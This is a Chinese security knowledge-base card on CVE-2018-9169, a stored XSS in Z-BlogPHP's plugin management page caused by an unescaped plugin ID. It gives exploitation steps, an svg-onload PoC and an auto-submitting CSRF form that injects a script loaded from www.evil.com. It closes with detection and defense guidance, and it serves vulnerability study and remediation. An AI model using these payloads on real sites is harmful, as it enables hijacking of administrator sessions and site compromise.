---
id: web-generic-xss-zblog-plugin-manage-pluginjs-pluginid-single-quote-stored-xss
title: Z-BlogPHP 插件管理列表 plugin.js 用单引号拼接插件 ID：新建 app_id=`aaaa'><svg onload=alert(1)>`，管理员打开插件管理页触发存储型 XSS（CVE-2018-9169，Self-XSS）
type: scenario
domain: web
path: web/generic/xss
technique: zblog-pluginjs-pluginid-single-quote-concat-stored-xss
tags:
- php
- zblog
- cve-2018-9169
- xss
- stored-xss
- plugin
- javascript
- quote-breakout
cve:
- CVE-2018-9169
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:46:02+08:00'
  notes: 已对照原文与图 11/12/13 核对：plugin.js 第 38 行单引号拼接插件 ID 的代码、插件管理页(图 13 显示 index.php?act=PluginMng)弹 alert(1)、浏览器容错把单引号输出成双引号导致属性拆散(图 12)等描述与原文一致；app_id 前 3~30 位字母数字可通过缺 $ 的正则、payload 以 <svg onload> 为例、CSRF 组合用反斜杠替代斜杠的说明均与原文一致；卡片将其定性为需管理员写入的存储型 XSS(Self-XSS)准确。无原文明示受影响版本，未设置。dedup 唯一 duplicate 为卡片自身。未在本地复现。
url: /docs/web/generic/xss/web-generic-xss-zblog-plugin-manage-pluginjs-pluginid-single-quote-stored-xss/
draft: false
kb_aliases:
- CVE-2018-9169
- Z-BlogPHP 插件管理 XSS
- Z-Blog plugin.js XSS
- Z-Blog 插件名 XSS
- plugin.js 单引号拼接 XSS
- app_id 存储型 XSS
---

## 一句话结论

Z-BlogPHP 插件管理页的 `plugin.js`（第 38 行）构造删除按钮时把插件 ID（app_id）直接拼进单引号属性的 HTML 串：`...href='"+bloghost+"zb_users/plugin/AppCentre/app_del.php?type=plugin&id="+t+"' title='删除该插件' ...`；在「新建插件」时把插件 ID 填成 `aaaa'><svg onload=alert(1)>`（前 4 位字母过校验、后缀任意），保存后管理员打开插件管理页（`index.php?act=PluginMng`）即触发存储型 XSS——原文称其为 Self-XSS（CVE-2018-9169），需管理员自己写入或经 CSRF 写入。

## 原理

- **注入点**：`/zb_user/plugin/AppCentre/plugin.js` 第 38 行（原文）：
  ```javascript
  $(this).parent().children().eq(4).append("&nbsp;&nbsp;&nbsp;&nbsp;<a class=\"button\"  href='"+bloghost+"zb_users/plugin/AppCentre/app_del.php?type=plugin&id="+t+"' title='删除该插件' onclick='return window.confirm(\"单击“确定”继续。单击“取消”停止。\");'><img height='16' width='16' src='"+bloghost+"zb_users/plugin/AppCentre/images/delete.png'/></a>");
  ```
  `t` 即插件 ID（app_id），未做 HTML 编码/转义就拼进 `href='...'`、单引号属性串 → 可用 `'` 闭合属性并用 `>` 闭合标签，再注入任意标签。
- **注入来源**：插件 ID 由 `plugin_edit.php` 新建插件时写入（见 [[web-php-rce-zblog-plugin-edit-appid-regex-nosuffix-mainphp-injection]]），其校验正则 `^[A-Za-z0-9_]{3,30}` 缺 `$` 锚点，前 3~30 位字母数字后允许任意字符（如 `aaaa'><svg onload=alert(1)>`）。
- **浏览器容错**：原文插的是单引号 payload，但页面输出的引号变成双引号/属性被拆散（图 12：`<a class="button" href="...id=AppCentre" )="" ||="" eval($_post[z])?="">'>' title='删除该插件' ...>`）——浏览器会容错纠正不规范的 HTML（补闭/改引号），且各内核行为不同；payload 需按浏览器实际补全结果来构造。
- **触发点**：插件管理页 `zb_system/admin/index.php?act=PluginMng`，页面加载插件列表后由 JS 渲染删除按钮所在行时执行（图 13：弹 `alert(1)`）。
- **前置**：payload 必须以 3~30 位字母数字开头才能通过 `CheckRegExp`；插件 ID 同时被当目录名，`/` 会与路径分隔符冲突导致创建失败，需要时可用 `\`（Windows 下会被转成 `/`）。
- **CSRF 组合**：`plugin_edit.php` 无 CSRF 校验，可跨站让管理员创建带 `<script src=...>` 的插件 ID（原文：`AppCentre'><script src=http:\\www.evil.com\exp.js>`），管理员访问插件管理即加载外部脚本——把 Self-XSS 变成跨站触发的存储型 XSS（详见组合链卡）。

## 触发条件

- 目标为带 AppCentre 插件的 Z-BlogPHP，管理员已登录后台。
- 攻击者能以管理员会话（或经 CSRF 让管理员浏览器）在 `plugin_edit.php` 新建 app_id 含 HTML/JS 的插件。
- 管理员打开插件管理页（`act=PluginMng`）触发列表渲染 —— 原文将其定为 Self-XSS（属于需要管理员交互的存储型 XSS）。

## 利用步骤

1. 管理员会话下在「新建插件」的插件 ID 填 `aaaa'><svg onload=alert(1)>`（通过缺 `$` 的正则），`app_path=main.php`，提交 `plugin_edit.php` 保存插件。
2. 打开插件管理页（`/zb_system/admin/index.php?act=PluginMng`），插件列表经 `plugin.js` 渲染，`<svg onload=...>` 注入到删除按钮 HTML 中并触发。
3. 组合 CSRF 形式：构造跨站表单 POST `plugin_edit.php`，`app_id` 填 `AppCentre'><script src=http:\\www.evil.com\exp.js>`（用 `\` 代替 `/` 避开目录名冲突），管理员打开插件管理页即加载外部 JS（原文 exp.js）。

## PoC

```text
# 新建插件时插件 ID（app_id）填：
aaaa'><svg onload=alert(1)>

# 管理员打开插件管理页（act=PluginMng）触发 alert(1)
GET /zblog/zb_system/admin/index.php?act=PluginMng
```

```html
<!-- 原文 CSRF 表单：用 app_id 里的 <script src> 把外部 exp.js 注入插件列表 -->
<form action="http://www.evil.com/zblog/zb_users/plugin/AppCentre/plugin_edit.php" method="POST" id="CSRF">
  <input type="hidden" name="app_id" value="AppCentre'><script src=http:\\www.evil.com\exp.js>">
  <input type="hidden" name="app_path" value="main.php">
  <input type="hidden" name="app_include" value="include.php">
</form>
<script>document.getElementById('CSRF').submit();</script>
```

## 变体与关联

- 同文组合链：[[web-generic-xss-zblog-csrf-plugin-script-xss-same-origin-ajax-getshell-cleanup-chain]]（CSRF 写入本 XSS → 管理员打开插件管理触发 → 同源 AJAX 用 CVE-2018-8893 建管理员 shell → 写免鉴权 con.php → 回调 → 删插件清痕）。
- 同文其它卡：[[web-php-rce-zblog-plugin-edit-appid-regex-nosuffix-mainphp-injection]]（CVE-2018-8893）、[[web-generic-file-upload-zblog-zba-plugin-unpack-xxe-xml-stream-write-webshell]]（CVE-2018-9153）。
- 同类「后台 JS 拼接未转义的名称字段 → 存储型 XSS」见 web/generic/xss 与 web/php/rce 下相关卡（如 [[web-generic-xss-admin-session-csrf-file-upload-edit-rce]] 的后台 XSS 场景）。
- 变体：payload 改成双引号形式可让插件管理页的痕迹更不显眼（原文提示）。

## 检测与防御

- 检测：`plugin_edit.php` 提交的 `app_id` 含 `'`、`"`、`<`、`>`、`(`、`)` 等非 `[A-Za-z0-9_]` 字符；`zb_users/plugin/` 下目录名含尖括号/引号；管理页出现含 `<svg`/`<script` 的插件名。
- 防御：服务端校验 app_id 只允许 `^[A-Za-z0-9_]{3,30}$`；`plugin.js` 输出前用 `encodeURIComponent`/HTML 转义插件 ID（或改用 `$('<a>').text(t)` 创建节点而非字符串拼接）；`plugin_edit.php` 加 CSRF Token；升级（原文：官方 2018-03-29 的修复只处理了 CSRF，链因此断开）。
